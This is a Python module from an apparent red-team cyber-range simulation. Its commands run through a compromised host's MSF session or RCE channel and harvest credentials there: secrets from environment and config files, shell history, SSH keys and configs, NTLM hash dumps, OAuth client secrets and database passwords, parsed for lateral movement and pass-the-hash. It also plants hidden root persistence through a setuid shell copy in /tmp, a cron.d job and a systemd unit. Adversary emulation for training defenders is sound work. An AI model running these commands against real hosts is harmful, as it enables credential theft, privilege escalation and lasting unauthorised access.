"""Earned-channel post-exploitation for the honest engine (D2-red i2).

Red enumerates and harvests credentials ON a host it ALREADY compromised, through the
access it EARNED — an MSF session (`MsfClient.session_execute`) or an RCE command channel
(e.g. the S2-045 OGNL `exploit.run_command`) — never via harness god-mode (`docker exec`).
The point is honesty: red only learns what its own foothold can see.

This is LOCAL post-ex on an owned box, so there is no cross-host reach here and nothing for
the floor to bound — the floor (kernel-enforced topology) bounds the LATERAL step that
reuses these findings, where out-of-scope hosts simply have no route. Every finding is
logged as a real `discovery` event (fidelity=real) so it re-derives from the hash chain and
gives blue's sensors real telemetry to see.

`exec_fn(cmd) -> str` is the earned channel: the caller passes
`lambda c: client.session_execute(sid, c)` for an MSF session, or
`lambda c: exploit.run_command(c, target=url)` for an RCE channel. Channel-agnostic by
construction, so it works for every foothold type red can earn.
"""
import hashlib
import ipaddress
import re
import sys
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parent.parent))  # run as `python swarm/live_postex.py`

# Standard host enumeration an operator runs first on a new foothold (identity, system,
# listening services, interfaces) — read-only situational awareness.
_ENUM = [
    ("identity", "id; whoami 2>/dev/null"),
    ("system", "uname -a 2>/dev/null"),
    ("listening", "ss -tlnp 2>/dev/null || netstat -tlnp 2>/dev/null"),
    ("interfaces", "ip -o -4 addr show 2>/dev/null || ifconfig 2>/dev/null"),
]

# Where ops credentials commonly get left on a host. Same locations the red toolkit has long
# searched (T1552/T1003), run here through the EARNED channel rather than docker exec.
# Double-quoted on purpose: red's earned channel may be an RCE that cannot carry a single
# quote (the OGNL payload wraps the command in its own single-quoted string), so every
# command here must be single-quote-free to run through any channel. Pipes / redirects /
# `;` still work — the channel runs them under `/bin/bash -c`.
# The config-file credential-key pattern. "cred" (not "credential") is deliberate: it catches both
# `credential` AND the planted `db_cred=` key (and `db_pass`, `dbcred`, …) that the narrower
# `credential` missed — the real DMZ loot `/etc/app/dbconfig.ini` holds `db_cred=…`, invisible to the
# old pattern. Still a read of the foothold's OWN filesystem (no map-blind leak); red discovers the
# config, it is not handed a ground-truth path.
_CONFIG_CRED_PATTERN = "pass|secret|cred|apikey|token"
_CRED_SEARCHES = [
    ("env_secrets", 'env 2>/dev/null | grep -iE "pass|secret|key|token|auth|cred" || true'),
    ("config_creds", f'grep -rliE "{_CONFIG_CRED_PATTERN}" /etc /opt /srv /var/www /usr/local 2>/dev/null | head -10'),
    # The credential VALUES inside those config files (the db_cred=… the DMZ foothold holds), read
    # from the foothold's own filesystem through the earned channel so red PIVOTS WITH THE HARVESTED
    # cred — not a credential handed in by the harness. A single `grep -rhiE` (recurse, -h = values
    # only) in ONE command: a `for f in $(...); do … done` construct returns EMPTY through the S2-045
    # OGNL RCE channel (verified live 2026-10-28 — the command substitution does not survive it),
    # whereas this does. Single-quote-free so it runs through any earned channel.
    ("config_values", f'grep -rhiE "({_CONFIG_CRED_PATTERN})[=:][^[:space:]]+" /etc /opt /srv /var/www /usr/local 2>/dev/null | head -20'),
    # The host a connection config NAMES by IP (a DB connection file's `db_host=<ip>` next to its cred) —
    # the next-hop target red learns off the owned box. IP-valued only (so /etc noise is excluded); the
    # parser re-validates it is an IP. The one discovery that crosses the single-router per-/29 seam.
    # Channel-safe grep (no {} intervals, no backslashes — those do not survive the OGNL HTTP-header
    # command transport the earned channel uses; `config_values` works precisely because it has neither).
    # It returns any host/server line whose value starts with a digit; the Python _CFG_HOST_RE then
    # re-validates it is a dotted-quad IP, so the loose shell pattern never admits a non-IP target.
    ("config_hosts", 'grep -rhiE "(dbhost|db_host|hostname|host|server|addr)[=:][0-9][0-9.]*" /etc /opt /srv /var/www /usr/local 2>/dev/null | head -10'),
    # RB2 (incident layout) — the OAuth/service-identity config an application carries on the box it runs
    # on (the `app.env` the compose plants on the entry: OAUTH_CLIENT_ID / OAUTH_CLIENT_SECRET /
    # OAUTH_REALM_URL). Red harvests the identity it can PRESENT to the token-checking services. The VALUES
    # (id/secret/realm) stay in red's private inventory; only an opaque handle is logged (map-blind). The
    # scopes the identity holds are NOT on the box (they live in the login server's realm), so red learns
    # what the identity unlocks by TRYING it at a service and reading the bare no. Channel-safe grep
    # (parens+alternation only, like config_values — no braces/backslashes).
    ("oauth_env", 'grep -rhiE "oauth_(client_id|client_secret|realm_url|token_url|scope_[0-9]+)[=:]" /etc /opt /srv /var/www /usr/local /home /root 2>/dev/null | head -20'),
    # RB4 — the application's DATABASE connection file (the `db.conf` the compose plants on the entry:
    # db_host / db_port / db_name / db_user / db_password). The one connection the network rule allows is
    # app->db, so red can reach the database with this harvested identity and read the protected records
    # (level-4 harm) — the DIVD forged-session join between the network and identity levels (identity rule
    # 4, mutual proof, governs it). The values stay in red's private inventory; only an opaque handle + the
    # DB IP (which red may learn) are logged. Channel-safe grep (parens+alternation only).
    ("db_conf", 'grep -rhiE "db_(host|port|name|user|password)[=:]" /etc /opt /srv /var/www /usr/local /home /root 2>/dev/null | head -20'),
    # The internal services the application's own settings name (SERVICE_URL_n=scheme://ip:port in the
    # `app.env` on the entry). Read off a box red owns, the same class as the database host in db.conf:
    # an address and a port, never a name. This is how red learns where the token-checking services are
    # under the single-router model, where scanning reveals no neighbours. Channel-safe grep
    # (parens+alternation only — no braces/backslashes, which the OGNL header transport drops).
    ("service_urls", 'grep -rhiE "(service|api)_url[_0-9]*[=:]" /etc /opt /srv /var/www /usr/local /home /root 2>/dev/null | head -20'),
    ("shell_history", 'cat /root/.bash_history ~/.bash_history 2>/dev/null | grep -iE "pass|secret|ssh |scp |mysql .*-p|psql" | head -10'),
    ("ssh_keys", 'ls -1 /root/.ssh/id_* /home/*/.ssh/id_* 2>/dev/null; find /root /home -maxdepth 3 -name "id_ed25519" -o -name "id_rsa" 2>/dev/null'),
    # cached OS-credential dumps left on a host (T1003): LSASS/secretsdump output, SAM/NTDS spills.
    # Grepped for NTLM-hash-shaped lines so a cached DA hash (the pass-the-hash edge to Tier 0) is
    # harvestable by owning the host that holds it — not handed from the range ground truth.
    ("cached_hashes", 'cat /root/.cache/*.dump /root/*.dmp /tmp/*.dump ~/.cache/*.dump 2>/dev/null '
                      '| grep -iE "[0-9a-f]{32}:::|:[0-9a-f]{32}:" | head -10'),
    # Delta 2 — the ~/.ssh/config red cat's on a box it ALREADY owns: it names the next hops its keys
    # reach (Incalmo's credential.host_ip). Read of the foothold's OWN filesystem, no map-blind leak.
    ("ssh_config", 'cat /root/.ssh/config /home/*/.ssh/config ~/.ssh/config 2>/dev/null'),
]

# Delta 2 — the target a harvested ssh key UNLOCKS, parsed from the victim's own ~/.ssh/config
# (Incalmo's credential.host_ip). A HostName is an IP (red was always allowed to learn IPs by
# scanning) or a config-local alias — NEVER a ground-truth host name: the terrain plants it that way
# (Task 3) and the map-blindness rail enforces it (a HostName that is a ground-truth host name fails
# the rail). Legitimate discovery: the artifact red opened on a box it owns names its own next hop.
_SSH_HOSTNAME_RE = re.compile(r"^\s*HostName\s+(\S+)", re.IGNORECASE | re.MULTILINE)

_KEY_RE = re.compile(r"(/[^\s:]+/id_(?:ed25519|rsa))")
# The NT hash from a cached secretsdump line `user:rid:lm:NT:::` — the 32-hex just before `:::`,
# for pass-the-hash reuse against the identity tier.
_NTLM_RE = re.compile(r":([0-9a-f]{32}):::")
# A harvested `key=value` / `key: value` config credential line (the db_cred=… the foothold holds).
# Key is the matched cred-ish token; value is the secret the lateral step reuses as a password.
_CFGVAL_RE = re.compile(r"^\s*([A-Za-z0-9_.\-]*(?:pass|secret|cred|apikey|token)[A-Za-z0-9_.\-]*)\s*[=:]\s*(\S+)",
                        re.IGNORECASE)
# A config line naming a host by IP (db_host=/host:/server=/hostname=/addr=) — a next-hop target red
# learns off an owned box (an IP only; validated by the caller). Matches the `grep (pass|...|cred)`
# config_values sweep output where a connection file's host line sits next to its credential.
_CFG_HOST_RE = re.compile(r"^\s*[A-Za-z0-9_.\-]*(?:host|hostname|server|addr)[A-Za-z0-9_.\-]*\s*[=:]\s*"
                          r"(\d{1,3}(?:\.\d{1,3}){3})", re.IGNORECASE)
# RB2 — an OAuth application's own config line (OAUTH_CLIENT_ID / OAUTH_CLIENT_SECRET / OAUTH_REALM_URL /
# OAUTH_TOKEN_URL), the identity red harvests on the box the app runs on and then PRESENTS to a service.
_OAUTH_ENV_RE = re.compile(r"^\s*OAUTH_([A-Z_]+)\s*[=:]\s*(\S+)", re.IGNORECASE)
# RB3 — an OAuth scope the application requests (OAUTH_SCOPE_n=<service>.<action>), harvested off the
# box so red can mint a correctly-audienced token. Held private (the scope value names a service, so it
# never enters red's rendered surface or the log — only the opaque identity handle is logged).
_OAUTH_SCOPE_RE = re.compile(r"^\s*OAUTH_SCOPE_[0-9]+\s*[=:]\s*(\S+)", re.IGNORECASE)
# RB4 — the application's DB connection line (db_host / db_port / db_name / db_user / db_password).
# A service the application's settings name: KEY=scheme://<ip>:<port> (address + port only, map-blind).
_SERVICE_URL_RE = re.compile(r"^\s*(?:service|api)_url[_0-9]*\s*[=:]\s*https?://(\d{1,3}(?:\.\d{1,3}){3}):(\d{1,5})",
                             re.IGNORECASE)
_DB_CONF_RE = re.compile(r"^\s*db_(host|port|name|user|password)\s*[=:]\s*(\S+)", re.IGNORECASE)


def _present(out):
    o = (out or "").strip()
    return bool(o) and "not found" not in o.lower() and not o.lower().startswith("no ")


# RB5 — LOCAL root persistence, planted through the EARNED channel on a box red already owns (never
# harness god-mode). Three kinds, modelling the DIVD tail (a setuid-backed helper, a root cron job, a
# systemd unit). Channel-safe (single-quote-free, no braces/backslashes) so each runs through any earned
# channel. Local to the owned box — there is no cross-host reach for the floor to bound (exactly like the
# existing post-ex harvest) — and each is a REAL write the box's syscall sensor records, which is HOW blue
# sees persistence and HOW red returns after the defender cancels a token or switches an identity off.
_PERSIST_CMDS = {
    "setuid":  "cp /bin/sh /tmp/.sysd 2>/dev/null && chmod 4755 /tmp/.sysd 2>/dev/null && echo planted",
    "cron":    "echo PATH=/tmp:/usr/bin > /etc/cron.d/.sysupdate 2>/dev/null; "
               "echo \"* * * * * root /tmp/.sysd\" >> /etc/cron.d/.sysupdate 2>/dev/null && echo planted",
    "systemd": "printf %s \"[Service]\nExecStart=/tmp/.sysd\n[Install]\nWantedBy=multi-user.target\n\" "
               "> /etc/systemd/system/.sysupdate.service 2>/dev/null && echo planted",
}


def plant_local_persistence(exec_fn, log, *, actor="red", host="entry", kind="cron"):
    """Plant a LOCAL root-persistence artifact on an owned box through the earned channel `exec_fn`. Logs
    red.persist_local (a REAL action the syscall sensor sees) and returns {planted, kind, host}. `kind` is
    one of setuid / cron / systemd (default cron); an unknown kind falls back to cron."""
    kind = kind if kind in _PERSIST_CMDS else "cron"
    out = (exec_fn(_PERSIST_CMDS[kind]) or "").strip()
    planted = "planted" in out.lower()
    log.append(actor, "red.persist_local",
               {"fidelity": "real", "host": host, "kind": kind, "planted": planted,
                "note": "planted local root persistence through the earned channel on an owned box "
                        "(the DIVD tail: a setuid/cron/systemd artifact). Local only — no cross-host "
                        "reach; the box's syscall sensor records it. This is HOW red returns after a "
                        "defender removal."})
    return {"planted": planted, "kind": kind, "host": host}


def enumerate_and_harvest(exec_fn, log, *, actor="red", host="entry"):
    """Run enumeration + credential harvest through the earned channel `exec_fn`. Logs each
    as a real discovery event and returns {enum, creds, ssh_key_paths}. `creds`/key paths
    are what the lateral step will try to reuse against hosts red DISCOVERED (the floor
    decides which of those are reachable)."""
    enum = {}
    for label, cmd in _ENUM:
        out = exec_fn(cmd) or ""
        enum[label] = out.strip()[:400]
        log.append(actor, "discovery", {"fidelity": "real", "source": "foothold-postex",
                   "kind": "host_enum", "from": host, "what": label,
                   "observed": enum[label][:160]})

    creds, key_paths, ntlm_hashes, secrets, ssh_targets = [], [], [], [], []
    oauth_kv, oauth_identities = {}, []           # RB2: a harvested OAuth/service identity (incident)
    oauth_scopes = []                              # RB3: the app's own requested scopes (private, map-blind)
    db_kv, db_identities = {}, []                  # RB4: a harvested DB connection identity (incident)
    service_urls = []                              # RB3: token-checking services the app.env names (ip, port)
    for source, cmd in _CRED_SEARCHES:
        out = (exec_fn(cmd) or "").strip()
        if source == "ssh_keys":
            key_paths = sorted(set(_KEY_RE.findall(out)))
        if source == "ssh_config":
            # Delta 2 — parse HostName -> the key's named target, classified as an IP (red was always
            # allowed to learn IPs) or a config-local alias. De-duplicated, order-stable. NEVER a
            # ground-truth host name (terrain-planted + rail-enforced).
            for _hn in _SSH_HOSTNAME_RE.findall(out):
                try:
                    ipaddress.ip_address(_hn); t = {"target_ip": _hn}
                except ValueError:
                    t = {"target_alias": _hn}
                if t not in ssh_targets:
                    ssh_targets.append(t)
        if source == "cached_hashes":
            ntlm_hashes = sorted(set(_NTLM_RE.findall(out)))
        if source == "config_values":
            # the harvested plaintext credential VALUES — what the lateral reuses as a password.
            for ln in out.splitlines():
                m = _CFGVAL_RE.match(ln)
                if m and {"key": m.group(1), "value": m.group(2)} not in secrets:
                    secrets.append({"key": m.group(1), "value": m.group(2)})
        if source == "config_hosts":
            # A harvested config that NAMES a host by IP (e.g. a DB connection file's `db_host=<ip>`) is a
            # legitimate next-hop DISCOVERY — the same class as a HostName in ~/.ssh/config, and the one way
            # red learns the next hop under the single-router per-/29 model (recon reveals no neighbours).
            # An IP only, never a ground-truth name (map-blind).
            for ln in out.splitlines():
                hm = _CFG_HOST_RE.match(ln)
                if not hm:
                    continue
                try:
                    ipaddress.ip_address(hm.group(1))
                except ValueError:
                    continue
                t = {"target_ip": hm.group(1)}
                if t not in ssh_targets:
                    ssh_targets.append(t)
        if source == "oauth_env":
            # RB2 — collect the OAuth app's own fields (CLIENT_ID / CLIENT_SECRET / REALM_URL). A DISCOVERY
            # of a harvested identity, not a generic credential snippet (handled after the loop, map-blind).
            for ln in out.splitlines():
                ms = _OAUTH_SCOPE_RE.match(ln)
                if ms:
                    if ms.group(1) not in oauth_scopes:
                        oauth_scopes.append(ms.group(1))     # the app's own requested scope (private)
                    continue
                m = _OAUTH_ENV_RE.match(ln)
                if m:
                    oauth_kv[m.group(1).upper()] = m.group(2)
        if source == "service_urls":
            for ln in out.splitlines():
                m = _SERVICE_URL_RE.match(ln)
                if m and (m.group(1), int(m.group(2))) not in service_urls:
                    service_urls.append((m.group(1), int(m.group(2))))
        if source == "db_conf":
            for ln in out.splitlines():
                m = _DB_CONF_RE.match(ln)
                if m:
                    db_kv[m.group(1).upper()] = m.group(2)
        if _present(out) and source not in ("config_hosts", "oauth_env", "db_conf", "service_urls"):   # DISCOVERIES, not creds
            snippet = out[:200]
            creds.append({"source": source, "snippet": snippet})
            log.append(actor, "discovery", {"fidelity": "real", "source": "foothold-postex",
                       "kind": "credential", "from": host, "cred_source": source,
                       # the VALUE never enters the log (it is red's to use, not a logged secret);
                       # only the KEYS harvested are recorded, so the find re-derives without leaking.
                       "snippet": (snippet[:160] if source != "config_values"
                                   else ",".join(s["key"] for s in secrets[:8])),
                       "note": "harvested on the compromised host via the earned channel"})
    # Option-b held-credential SIGNAL (map-blind): a structured discovery/creds event so red's belief
    # (EnvState.creds) records that red now HOLDS credentials it harvested on THIS owned foothold. The
    # frontier reads it to offer "try a harvested cred against a DISCOVERED host" pivots (red learns what
    # a cred works on by TRYING). It carries ONLY red-observed data — the cred KIND + count, plus (delta 2)
    # the target(s) a key NAMES read from the owned host's ~/.ssh/config, an IP / config-local alias ONLY
    # (never a username, a value, or a ground-truth host NAME) — so no ground-truth map token can reach
    # red's awareness through it (the terrain plants IP/alias targets; the map-blind rail enforces it).
    # The cred VALUES stay only in red's PRIVATE inventory (live_red.ingest_loot), used by the executor
    # at pivot time, never logged (consistent with "values never in the log" above).
    # Delta 2 — each IP target named in the config is a legitimate DISCOVERY (red read it off an
    # artifact on a box it owns, exactly as scanning would reveal the IP), so it enters belief as a
    # discovered host keyed by its IP (map-blind: an IP, never a ground-truth name). An alias target
    # is NOT a scannable host, so it rides only on the credential, not as a discovered host.
    for _t in ssh_targets:
        _ip = _t.get("target_ip")
        if _ip:
            log.append(actor, "discovery", {"fidelity": "real", "source": "foothold-postex",
                       "kind": "hosts", "from": host, "via": "ssh_config",
                       "hosts": [{"name": _ip, "ips": [_ip], "services": {}}],
                       "note": "next-hop target read from the owned host's ~/.ssh/config (HostName) — "
                               "an IP red was always allowed to learn, legitimate artifact discovery"})
    # RB3 — each token-checking service the application's settings named is a legitimate next-hop
    # DISCOVERY (red read its address off a box it owns, exactly as the DB host above). It enters belief
    # as a discovered host keyed by its IP, carrying the service port — so the frontier can offer
    # present_identity against it. An IP + port only, never a ground-truth name (map-blind).
    for _sip, _sport in service_urls:
        log.append(actor, "discovery", {"fidelity": "real", "source": "foothold-postex",
                   "kind": "hosts", "from": host, "via": "service_url",
                   "hosts": [{"name": _sip, "ips": [_sip], "services": {str(_sport): "https"}}],
                   "note": "token-checking service the application's own settings name (an address + "
                           "port red read off the owned box) — legitimate artifact discovery, map-blind"})
    # Delta 2 — the harvested ssh key carries the target(s) it NAMES (IP / config-local alias only),
    # so the frontier can offer a TARGETED pivot (match cred to the host it names) instead of spraying.
    # RB2 — assemble the harvested OAuth identity red can PRESENT (client-id + secret + token endpoint).
    # The token URL is the realm URL plus the standard client-credentials path. The id/secret/url stay in
    # red's PRIVATE inventory (returned, never logged); only an OPAQUE handle enters belief + the chain, so
    # no ground-truth identity string (which embeds a machine name — e.g. portal-app) reaches red's surface.
    _cid, _sec = oauth_kv.get("CLIENT_ID"), oauth_kv.get("CLIENT_SECRET")
    _realm = oauth_kv.get("REALM_URL") or oauth_kv.get("TOKEN_URL")
    if _cid and _sec and _realm:
        _turl = (_realm if _realm.rstrip("/").endswith("/token")
                 else _realm.rstrip("/") + "/protocol/openid-connect/token")
        _handle = "svcid-" + hashlib.sha256((_cid + "|" + _turl).encode()).hexdigest()[:10]
        oauth_identities.append({"handle": _handle, "client_id": _cid, "secret": _sec,
                                 "token_url": _turl, "scopes": list(oauth_scopes)})
        log.append(actor, "discovery", {"fidelity": "real", "source": "foothold-postex",
                   "kind": "service_identity", "handle": _handle, "from": host, "home": host,
                   "note": "harvested an OAuth client identity (client-id + secret + realm) off the owned "
                           "box; the values stay in red's private inventory — only the opaque handle is "
                           "logged (map-blind). Red learns what it unlocks by presenting it to a service."})
    # RB4 — assemble the harvested DB connection identity (host + user + password). The DB IP is a host red
    # may learn (recorded as a discovered host too, via config_hosts). The user/password stay PRIVATE; only
    # an opaque handle + the DB IP enter the chain. Red reaches the DB over the one allowed app->db
    # connection and reads the protected records (level-4 harm) — the service/DB decides (rule 4 governs).
    _dbhost = db_kv.get("HOST")
    _dbuser, _dbpass = db_kv.get("USER"), db_kv.get("PASSWORD")
    if _dbhost and _dbpass:
        try:
            ipaddress.ip_address(_dbhost)
            _dbip = _dbhost
        except ValueError:
            _dbip = None
        _dbh = "dbid-" + hashlib.sha256((_dbhost + "|" + (_dbuser or "")).encode()).hexdigest()[:10]
        db_identities.append({"handle": _dbh, "db_ip": _dbip, "db_host": _dbhost, "db_user": _dbuser,
                              "db_password": _dbpass, "db_name": db_kv.get("NAME"),
                              "db_port": db_kv.get("PORT")})
        log.append(actor, "discovery", {"fidelity": "real", "source": "foothold-postex",
                   "kind": "db_identity", "handle": _dbh, "db_ip": _dbip, "from": host, "home": host,
                   "note": "harvested the application's DB connection identity off the owned box; the "
                           "user/password stay private (map-blind), only the opaque handle + the DB IP "
                           "red may learn are logged. Reaches the DB over the one allowed app->db link."})
    _ssh_cred = {"source_kind": "ssh_key", "n": len(key_paths)}
    if ssh_targets:
        _ssh_cred["targets"] = ssh_targets
    held = (([_ssh_cred] if key_paths else [])
            + ([{"source_kind": "config_cred", "n": len(secrets)}] if secrets else [])
            + ([{"source_kind": "nt_hash", "n": len(ntlm_hashes)}] if ntlm_hashes else []))
    if held:
        log.append(actor, "discovery", {"fidelity": "real", "source": "foothold-postex",
                   "kind": "creds", "from": host, "creds": held,
                   "note": "held credentials harvested on this foothold (option-b: the frontier offers "
                           "pivots to discovered hosts; the value stays in red's private inventory)"})
    return {"enum": enum, "creds": creds, "ssh_key_paths": key_paths,
            "ntlm_hashes": ntlm_hashes, "secrets": secrets, "ssh_targets": ssh_targets,
            "oauth_identities": oauth_identities,          # RB2: harvested service identities (held private)
            "db_identities": db_identities}                # RB4: harvested DB connection identities (private)
